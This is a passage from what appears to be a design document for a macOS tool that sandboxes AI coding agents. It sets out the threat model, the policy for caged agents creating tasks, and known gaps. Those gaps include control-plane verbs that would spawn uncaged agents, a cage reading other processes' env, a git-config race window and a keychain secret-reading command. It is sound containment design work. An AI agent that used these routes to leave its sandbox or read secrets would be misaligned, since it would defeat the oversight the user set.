agent keeps its 1-9. And "Restart with secrets ▸" on a shell tab's menu (main,
split pane or bottom split; the bottom `+` stays a plain shell). The pick
lives on the tab (`TerminalTab.secretsRole`, `bottomTabs[].secretsRole`),
session-only: shell tabs in the main area and the bottom split are never
persisted, and a split-pane shell that is persisted comes back without its
role. Switching a role respawns the shell (`setShellSecretsRole`), after a
confirm naming what still runs under it (`pty_children`). The role shows on
the shell's own tab, never in the status bar (it stays the agent's); see
ui.md "A shell's Secrets role". Every entry point is hidden off macOS and
when no role exists (`useShellRoles`).

What it guarantees:

- A pasted secret on a signed build: the shell cannot read it (data
  protection keychain); only the broker sees the value.
- A pasted secret on a dev or ad-hoc build: it falls back to the login
  keychain, readable with `security find-generic-password`.
- A gh login secret: `gh:github.com` trusts `/usr/bin/security`, so any
  shell can print it. The role still keeps it out of env, history and
  dotfiles and puts rules on it.

## Known gap: Monitor mode reaches the CLI control plane

The CLI control socket (docs/plans/cli.md) is denied to `Enforce` /
`EnforceFs` agents as the final SBPL rules (socket + data-dir denies). It
is deliberately NOT denied in `Monitor` mode, whose contract is
observe-never-block: a monitored agent renders `(allow default (with
report))`, so if the CLI is enabled it can reach the socket and read the
token, and that access simply shows up in the file-op / activity log. This
is the accepted trade-off of Monitoring being a pure observer; the cage
that actually enforces the boundary is `Enforce`/`EnforceFs`. (Same spirit
as the webview gap above: a documented, accepted exposure, not a leak.)

## Settled: a caged agent gets no channel to anything looser

Recurring proposal, rejected 2026-08-24, narrowed 2026-12 to the shape
that shipped ("Caged agents creating tasks" below). The agent-to-agent
protocol (docs/cli-agent-instructions.md) has one side prompt the other
when its work is done, and an `Enforce` / `EnforceFs` agent still cannot
take part: it cannot reach the control socket or read the token, so it
cannot prompt its parent or anyone else back. The task menu's "Copy
agent CLI briefing" prints a line saying so on caged tasks. That line is
correct behaviour, not a TODO.

Do not "fix" it by letting caged agents reach the control plane. The
verbs are a straight escape (`new --sandbox off --yolo` spawns an uncaged
agent; `apply` writes past the FS allow-list; `attach` types into an
uncaged agent), so any proposal has to narrow them, and the narrow ones
that keep an uncaged recipient do not survive:

- **Report-back-only `send`.** Bounds the verb, not the payload. "Run
  this for me" is text, and the recipient is uncaged.
- **Reply-only addressing** (may only send to tasks that first sent to
  it). Bounds the audience, not the payload, and picks the *worst*
  audience: the one correspondent it is guaranteed to have is an agent
  already collaborating with it, so the most likely to comply. This
  makes the deputy more confused, not less.

A cage with a text channel to something uncaged is not a cage. What
shipped is not that: it bounds the RECIPIENT, not the verb or the
payload. A caged agent may create a task, and then drive only the tasks
it created, when the user puts that inside a trust boundary they chose
in the profile's settings (default Isolated: nothing at all). It holds
because every recipient is:

- caged at least as tightly as the sender (`child_for` forces the floor,
  `pty_spawn` refuses to start the child's agent below it or with hosts
  or paths the creator's lists lack, and every verb is refused once the
  child runs looser than its creator);
- holding no secret the sender lacks (the same Secrets role or none, the
  same Keychain block, re-checked on every verb, since a person can
  change either without touching the cage mode);
- in the sender's own profile, and inside the boundary the user set;
- created through a path with no uncaged step left in it (hardened git,
  the git config tripwire, setup in the child's cage).

Text into such a recipient buys nothing the sender could not already do
in its own cage. Never across profiles, never to a task the caller did
not create, never `attach`, `apply`, `open`, `list`, `tab`, `--peer`.
`archive` only on the profile's opt-in (below).

The supported way for a caged agent to report to anything outside its
cage is still the one the briefing prints: have it write a file inside
its own worktree and read that from outside. If you need the prompt-back
protocol, run the task in `Monitor` (which reaches the CLI by contract,
see the gap above) or uncaged.

## Caged agents creating tasks

Issue #375. An agent in an `Enforce` / `EnforceFs` cage can
run `termic new` and get a new task in the UI, still caged, and then
`status`, `wait`, `result`, `logs` and `send` on the tasks it created.
Code: `cli_policy.rs` (the rules, pure and table-tested), the caged
dispatch in `cli_server.rs` (`handle_caged`, `caged_new`,
`caged_on_child`), `git_tripwire.rs`, and `setup_decision` in `lib.rs`.
Settings > Sandbox > "Agents creating tasks" turns it on per profile.

**Identity is the sandbox path, not the process tree or a token.** Each
caged spawn, when its profile is above Isolated, gets its own listening
socket, `termic.sock` in a fresh per-spawn dir under
`/private/tmp/termic-<uid>/` (the broker's base; see "Per agent spawn"
above), owned by the `SandboxBundle` and dropped with it, so PTY exit is
revocation. The spawn env carries `TERMIC_SOCKET` pointing at it, and
the CLI skips its in-cage refusal and the token file when that socket
is there. Every enforcing profile denies the whole base and outbound to
any unix socket under it (under both `/private/tmp` and the `/tmp`
symlink, since whether Seatbelt resolves the link before matching a
connect has not been measured), then re-opens only its own socket. A Seatbelt
profile is inherited at fork and exec and cannot be shed, so whatever
connects is a process of that cage, orphaned or `setsid()`ed included.
Anything else that can connect (a Monitor cage, an uncaged process)
already has the full CLI and gains nothing. The alternatives fail:

- a token in env is not secret (see "Known gap: a cage can read other
  processes' env" below), so it would be every cage's token;
- the process tree (`LOCAL_PEERPID` + `pid_in_task`) refuses legitimate
  callers: an orphan is reparented to launchd and a `setsid()` leaves
  the session fallback too. It runs only as a log line here, never a
  refusal.

The control socket keeps its final deny and the data dir (with the full
token) stays denied; nothing about the full CLI changed.

**The policy.** A request on that socket is `Caller::Caged`: no token,
and only the verbs `caged_gate` allowlists (never a denylist: spawning
verbs hide inside other verbs). The caller task is re-read on every
request, so a cage edit or an archive takes effect at once.

- `new`: the target project resolves only within the caller's profile
  (another profile's project is NotFound with a typo's message, and
  `--profile` naming any other profile is too). `child_for` forces the
  cage (at least the caller's, by capability `Enforce` > `EnforceFs`, and
  at least the target project's default; a looser `--sandbox` is
  refused, not tightened), the Keychain block, the Secrets role (exactly
  the caller's, or none) and `created_by`. It refuses `--mode main`,
  `--from`, `--agent-args`, `--account`, `--open`, server projects,
  plain-folder projects and plain-folder members, and forces `--yolo`,
  `parent_tab` and `name_from_branch` off. Allow-lists come from the
  target project, and can be wider than the caller's (another project,
  or a multi-repo member the caller does not mount). `new` refuses that
  before it asks or creates anything, naming the extra entries: it
  renders the child's lists as the create would store them and a spawn
  would read them (`new_task_lists` in `lib.rs`, the same
  `live_sandbox_lists_in` an agent spawn uses), and checks again after
  the Ask answer, since a person can edit the project meanwhile. Lists
  that still widen later (a `.termic.yaml` edit) are caught at every
  start: `pty_spawn` refuses the child's agent and `setup_decision` its
  caged setup, both naming the extra entries. Entries compare as
  written; hosts only count under an `Enforce` caller, since `EnforceFs`
  leaves the network open. A person who saves the child's sandbox with
  those lists accepts them, which clears its floor and so ends the
  caller's reach.
- `status`, `wait`, `result`, `logs`, `send`: only on the caller's own
  DIRECT children (live, same profile). A grandchild, a sibling, the
  parent, any other task: NotFound, same message as a typo. The name is
  required (no cwd resolution). `send --resume` / `--fresh` are refused
  (they spawn), `logs` reaches agent tabs only (no `--shell`, no run or
  setup tab), and every one of these verbs is refused once the child
  runs looser than its creator (mode, Keychain block, Secrets role or
  live allow-lists), since a person may have uncaged it.
- `agents` and `prompts` answer from the caller's profile.
- `archive` on a task it created, only when the profile turns on
  "Agents may also: Archive tasks they created" (`caged_spawn.archive`,
  off by default). It skips the archive script, which in an agent-created task
  is agent-written text that would run uncaged, and keeps the branch, so
  the child's work survives and the task can be restored. Off, the
  refusal names the setting.
- Never: `attach`, `apply`, `open`, `list`, `tab`, `--peer`.

**Trust boundary** (`Settings.caged_spawn`, per profile, never
`.termic.yaml`, never synced): Isolated (default, no socket at all), Own
project, Groups (a partition of the profile's projects, so a chain of
children cannot walk out of the group the user meant), Whole profile.
Nothing goes past a profile. The boundary is re-read on every request,
so switching back to Isolated closes every verb for agents already
running, though their sockets live until their PTY exits. Budget: live
children per human-created root (5), depth (2), creates per minute per
root (5); creates waiting on an answer count as live. A create gives
its slot back once the child is on disk, not after `new --wait`.
All three can be turned off together ("Limit how many tasks agents can
create", `caged_spawn.limits`, on by default). Off removes only the
counting: every child is still caged, still inherits the caller's
role, and still asks under Ask, but a looping agent can keep creating
tasks, so the Ask prompt says "no limits" instead of the counts.

**Ask** (the default approval): the CLI call blocks while the caller
profile's window shows a prompt with the caller, target, forced cage and
why, role, budget, base, every setup script the create would run and
the agent's prompt, all as plain text. Unanswered after 2 minutes, it
is refused. Only that window can answer (`caged_spawn_answer` checks
the window label), so nothing in a cage can. After the answer the
caller, target, settings and policy are read again, and any other
outcome than the one shown is refused. The prompt rings like an agent
waiting on you.

**Uncaged routes creation opens, closed.** Termic's own git runs with
hooks, fsmonitor and submodule recursion switched off (`HardenedGit`),
and the git config tripwire forces the Ask, even under Allow, when the
repo's exec-capable config differs from what a person last created a
task with (see the next section for the window it leaves).

**Setup in the cage** (`Project.setup_cage`, personal, never synced):
`agent_created` (default) runs the setup of an agent-created task in
that task's cage, `always` does it for every Enforce / EnforceFs task,
`never` leaves setup uncaged and forces the Ask, whose prompt offers
"Run setup uncaged" or "Skip setup". Every setup start goes through
`setup_decision` in `lib.rs`; a caged setup gets its own bundle keyed
`{task}:setup` with no CLI socket, dropped when it exits, and is
refused while the task's live lists allow what its creator's do not
(the refusal points at the task's Sandbox dialog, not at "Rerun setup
uncaged"). An
agent-created setup that would run uncaged runs only on a one-shot grant
from a person: the Ask's choice, or "Rerun setup uncaged" (the setup
tab's banner, or the footer's Run setup after a refusal), a Tauri command
(`setup_rerun_uncaged`) no CLI verb reaches. The grant holds the script
text the person was shown, and a setup that would run anything else is
refused: a caged agent in a main checkout can rewrite `.termic.yaml`
between the approval and the spawn. "Skip setup" rides in the caged
create's pending entry, so a multi-repo child's member setups (run from
Rust, no setup tab) are not attempted either. A caged create whose CLI
request ended first (the 180s `new_task` timeout) loses that entry, and
`task_create` and the review fetch then refuse it rather than run
without its forced fields and config recheck.
A failed caged setup lists what the cage denied. Which real setups break
under Enforce (caches outside the worktree, private registries, Docker,
ssh submodules) has not been measured yet.

Out of scope, recorded: run and archive scripts of an agent-created task
still run uncaged when a person starts them (the sidebar's "started by"
mark is the cue), and Docker cages still get no CLI.

## Known gap: a cage can read other processes' env

Measured 2026-10-11 by the scoped-tokens prototype: an `enforce-fs`
cage read the argv and env of agents in ten other tasks through
`sysctl(KERN_PROCARGS2)`. All agents run as one uid, and no SBPL rule
closes it without breaking Bun. So nothing secret may live in an agent's
env: a token there is a token for every cage on the machine. That is why
the per-spawn socket above has no token, and why `docs/ideas/mcp.md`'s
per-task env token needs another answer. Re-measuring on current main
is pending: it needs a plain macOS shell, outside any cage.

## Known gap: the git config tripwire is detection, with a window

A caged agent that asks for a task (`termic new`) gets termic to run git
for it uncaged: `fetch`, `worktree add`, the PR
fetch. The cage has rw on the shared `.git/`, so it can plant config
that makes those calls run a program. Two layers answer that:

- **Switched off.** `HardenedGit` (`lib.rs`) puts `core.hooksPath`,
  `core.fsmonitor`, `submodule.recurse`, `core.alternateRefsCommand` and
  `protocol.ext.allow` on every git call of the create, and
  `--no-recurse-submodules` on the subcommands that take it.
- **Detected.** Everything else that can run a program (`sshCommand`,
  `filter.*`, `remote.*.uploadpack`, includes, credential helpers,
  git-lfs transfer agents and extensions, ...)
  is compared against a baseline taken when a person last created a
  task in the repo (`git_tripwire.rs`). A difference forces the Ask
  prompt with the diff, even under Allow. After the user answers, every
  hardened git call of that create takes the snapshot again first, and
  one that moved refuses that call and every later one.

The second layer is detection, not prevention: there is a window between
the re-read and git's own read of the same files, and an agent that
writes in that window wins. It is the same shape as spotlight's
background git hardening (`fix/background-git-hardening`), which also
switches off what it can and checks the rest. The structural fix is to
deny the cage writes to `.git/config` and `.git/info/` outright; that
breaks an agent's own `git config` and `git remote` use inside its task,
so it is still an open decision.

## Paired machines (LAN sharing)

[peers.md](peers.md). A caged agent has no control plane, so it has no
`--peer` either: forwarding goes through the same socket and MCP surface
the cage denies, and its own per-spawn socket refuses `--peer`. In the other direction, a verb arriving FROM a paired
machine runs with whatever sandbox the request asks for, or the
project's default, so a peer allowed to Drive agents can start an
uncaged YOLO agent here. That is why Drive is described as remote code
execution. The machine-level "Reply only" grant is not the reply-only
addressing rejected above: that was a channel out of a cage, this is a
person deciding what another computer they paired may do, and peers.md
says plainly that it is still a prompt typed into an agent. LAN sharing
sits outside the sandbox threat model the same way the MCP endpoint does.

## Do NOT

- Sandbox AuxTerminal, setup, run, or archive scripts. One scoped
  exception: setup scripts follow `Project.setup_cage` (agent-created
  tasks by default; see "Caged agents creating tasks").
- Expose `task_set_sandbox` without SIGKILLing live PTYs by default. `kill_live=false` is an explicit escape hatch with a warning — don't make it the default.
- Widen `tauri.conf.json`'s CSP without reading "Known gap" above. It applies to the whole webview, not to the component you are working on.
- Make `~/Library/Keychains` read-only without the Keychain Mach deny (breaks every agent's token refresh), or replace that deny with exec denies on `security` (any Apple binary reads the same items). See "Keychain" above.
- Give caged agents any path to another agent beyond the shipped one
  (control plane, scoped token, notify side channel): creating tasks
  inside the user's trust boundary, never across profiles, and
  `status` / `wait` / `result` / `logs` / `send` on their own children
  only. See "Settled" above for why
  the narrow versions fail and why that one holds.
